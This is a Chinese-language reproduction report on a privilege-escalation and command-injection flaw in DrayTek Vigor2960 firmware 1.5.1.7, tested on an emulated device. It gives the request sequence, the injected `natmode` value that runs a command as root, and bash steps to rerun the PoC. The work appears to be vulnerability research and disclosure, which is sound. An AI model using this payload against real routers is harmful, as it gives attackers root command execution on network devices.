# VULN-operator-l4-settable-eval —— DrayTek Vigor2960 1.5.1.7 operator（level 4）会话越权触达 `set_table` 并获 root 命令执行（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `login`（0x2ba84 → 0x2b70c）与 `set_table`（0x26aa0）
- 触发机理：
  - `login` 用 `getpwnam`/`crypt` 认证后，用主组名（`getgrent` 的 `gr_name`）当角色；等级映射 0x2bf8c..0x2c02c 为 `root/admin=7`、`operator=4`、`user=1`、`sslvpnuser=3`
  - 前端 `/www/assets/root-menu.xml` 注释写 `minaccess user:1 operator:3 admin:7`（界面以为 operator=3），但**服务端给 operator=4**；而 0x1e0d4 权限门判断是 `level > 3`（`set_table` 0x26ae0 `cmp r3,#3; ble`），于是 operator 直接通过管理员门
  - `set_table` 的 `options[]` 值零过滤（0x15664 → `uci_set`）；同一请求的 `config_apply ipsec_policy` → `tunnel_add` 第 259 行 `eval \`uci show ...\`` 又把值 `natmode=1; id>/tmp/<m>; true` 重新解析执行
- 可观察现象（HTTP）：
  - 认证：`login` 用 `rv4oper`（主组 `operator`，gid 501）→ 响应正文 `operator`，`/fw/tmp/session.json` 里该 session 的 `level` 为 **4**
  - 认证：`login` 用 `rv4user`（主组 `user`，gid 502）→ 正文 `user`，`level` 为 **1**
  - 对照（良性）：operator 会话 `set_table` add `ipsec_policy` `natmode=1` → HTTP 200 `status 0`，无 marker
  - 对照（权限门）：同一条触发请求改用 level-1 用户会话 → HTTP 200 `status 1`（`level > 3` 拒绝），无 marker
  - 触发：operator 会话 `set_table` modify `natmode=1; id>/tmp/<marker>; true` → HTTP 200 `status 0`，容器内 `/tmp/<marker>` = `uid=0(root) gid=0(root)`
  - 存储值：`uci get ipsec_policy.<n>.natmode` 原样返回 `1; id>/tmp/<marker>; true`
- 证据（本目录）：
  - `evidence/VULN-operator-l4-settable-eval.pcap` —— 108 帧真实 dumpcap 抓包（sha256 `e6f5e1416dbfca3b9d722e15c0705447ff029f69ada5e2f185301101c0651a77`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-operator-l4-settable-eval.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要一个**主组为 `operator`（gid 501）的本地账号**。出厂快照只有 `admin`（gid 500）；PoC 用 `docker exec` 往 `/fw/etc/persistence/data/passwd` 追加/替换 `rv4oper`（uid 602、gid 501、口令哈希 `openssl passwd -1` 现算）——等价于管理员在设备上创建的 operator 账号；同时建 `rv4user`（uid 601、gid 502）做门限对照
- 需要 `docker exec` 读回 marker（chroot 的 `/tmp` = 容器 `/fw/tmp`）与 `session.json` 的 `level` 字段（PoC 只读取 `username`/`level`，不输出 session key）
- 触发值只跑 `id`（重定向进 marker），未做破坏性操作
- 明确规定不覆盖：真机；口令/LDAP/SSLTunnel 登录分支的其它角色（`sslvpnuser`=3 等）；其它 54 处 `level > 3` 门；`set_table` 的其它 sink（`eval $(uci mshow ...)` / `eval sed`）——本次用 `ipsec_policy` 的 `uci show` eval 作代表

## 3. 复现环境

- 固件：`Vigor2960 1.5.1.7`（revision 8229）UBIFS rootfs 解包到镜像 `/fw`；ARM 32-bit EABI4 LSB（glibc 2.7）
- 容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）；`/etc/passwd` → `/etc/persistence/data/passwd`；会话表 `/var/session.json`（`/fw/tmp/session.json`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（**本次验证实例**：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`）；验证完 `docker rm -f`

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
timeout 90 bash -c 'until curl -s --noproxy "*" -o /dev/null -w "%{http_code}" \
  http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done'
cd "$PROJ"
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
  poc/vuln-operator-l4-settable-eval.py --target http://127.0.0.1:18096 \
  --cve VULN-operator-l4-settable-eval --project "$PROJ" \
  --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 单独试跑：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-operator-l4-settable-eval.py --target http://127.0.0.1:18096`（PoC 自己建账号，幂等）。

本次生成该 PCAP 的实例：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`（`evidence/MAP.tsv` 可查）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-operator-l4-settable-eval.pcap`，108 帧，sha256 `e6f5e1416dbfca3b9d722e15c0705447ff029f69ada5e2f185301101c0651a77`
- 本次运行 nonce：`RV-e813dea77c1dccaadb97769e`（见 `MANIFEST.json`；PCAP 原始字节可检索），`verified_at` `2026-12-22T04:15:54Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18124`，started_at=`2026-12-22T04:08:54Z`，stopped_at=`2026-12-22T04:09:06Z`，tag=`rv-VULN-operator-l4-settable-eval-1797912534-2506105`
- 逐流摘要（共 7 个 POST / 7 个响应；全部请求带 `X-Repro-Nonce` 头）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 `disable` |
| 20 | `action=login`（base64 用户名 `rv4oper` / 口令） | 26 | 200 `operator` + `Set-Cookie: SESSION_ID_VIGOR` |
| 36 | `action=get_validation_code` | 42 | 200 `disable` |
| 52 | `action=login`（base64 用户名 `rv4user` / 口令） | 56 | 200 `user` + `Set-Cookie: SESSION_ID_VIGOR` |
| 66 | `set_table` add `ipsec_policy.rv4oRVe813dea7`（ipsec-rule）`state=disable, natmode=1`（operator 会话，良性对照） | 72 | 200 `status 0` |
| 82 | `set_table` modify 同 section `natmode=1; id>/tmp/rv4op_RVe813dea7_m; true`（**level-1 用户会话**，门限对照） | 88 | 200 `status 1` |
| 98 | 同一 modify，**operator 会话**（触发） | 104 | 200 `status 0` |

### 5.2 关键响应 / 容器观测

- `session.json`：`rv4oper` 的 session `level=4`；`rv4user` 的 session `level=1`（PoC 只打印 level，不打印 key）
- 帧 98→104（operator 触发）后：`/fw/tmp/rv4op_RVe813dea7_m` = `uid=0(root) gid=0(root)\n`（24 字节）
- 帧 82→88（level-1 用户会话同请求）：`{"response": {"status": 1,...}}`，marker **未创建**
- 帧 66→72（operator 良性 add）：`status 0`，marker **未创建**
- 存储值：`chroot /fw /sbin/uci get ipsec_policy.rv4oRVe813dea7.natmode` → `1; id>/tmp/rv4op_RVe813dea7_m; true`
- 每次请求都带 `X-Repro-Nonce: RV-e813dea77c1dccaadb97769e`，该值也出现在 marker 路径里

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 账号 | `rv4oper` gid 501；`rv4user` gid 502 | passwd 中各有 1 条 | 各 1 条 |
| 认证 | login `rv4oper` | 正文 `operator`，session level=4 | 200 `operator`，level 4 |
| 认证 | login `rv4user` | 正文 `user`，session level=1 | 200 `user`，level 1 |
| 对照（良性） | operator 会话 add `natmode=1` | `status 0`，无 marker | 200 `status 0`，无 marker |
| 对照（门限） | 触发请求 + level-1 会话 | `status 1`，无 marker | 200 `status 1`，无 marker |
| 触发 | operator 会话 modify `natmode=1; id>/tmp/<m>; true` | `status 0`，marker=root | 200 `status 0`，marker `uid=0(root) gid=0(root)` |
| 存储 | `uci get ...natmode` | 原样返回 payload | 原样返回 |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证 WAN 侧暴露
- operator 账号是 PoC 通过 `docker exec` 写入本地 passwd 的模拟（出厂无数 low-priv 账号）；真机上需要管理员先建 operator 账号，未验证 UI 建号路径
- 只验证了 `set_table` 这一个 `level > 3` 门；其它 53 处 `bl 0x1e0d4` 门（如 `apply`、`doCfgExport`、`ldap_search_dn`）未逐一动态测试
- 只验证了 `operator=4` 与 `user=1` 两个角色；`sslvpnuser=3`（LDAP/SSLTunnel 分支）等未测
- 注入只执行 `id`（写 marker），未做持久化/横向利用
- PCAP 里可见本 PoC 自建 lab 账号 `rv4oper`/`rv4user` 的 base64 用户名与口令（仅本地仿真测试凭据，不是真实设备凭据；报告不写会话 Cookie 值）
- hunt 阶段证据在 `../draytek_vigor2960_1.5.1.7_hunt10/hunt/findings/VULN-operator-l4-settable-eval.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `login` 0x2ba84 → 0x2b70c（`getpwnam`/`crypt`/`getgrent`）、等级映射 0x2bf8c..0x2c02c、`set_table` 0x26aa0（`0x26ae0 cmp r3,#3; ble`）、门 0x1e0d4；`/www/assets/root-menu.xml` 的 `minaccess` 注释；`/etc/init.d/ipsec_policy` 第 259 / 261 行
- 关联：`VULN-ipsecpolicy-ucishow-eval`（同一 sink 的 admin 前提报告）、`VULN-modifyrow-lowpriv`（level > 0 门）
- CWE-269: Improper Privilege Management / CWE-78（命令注入作为影响面）
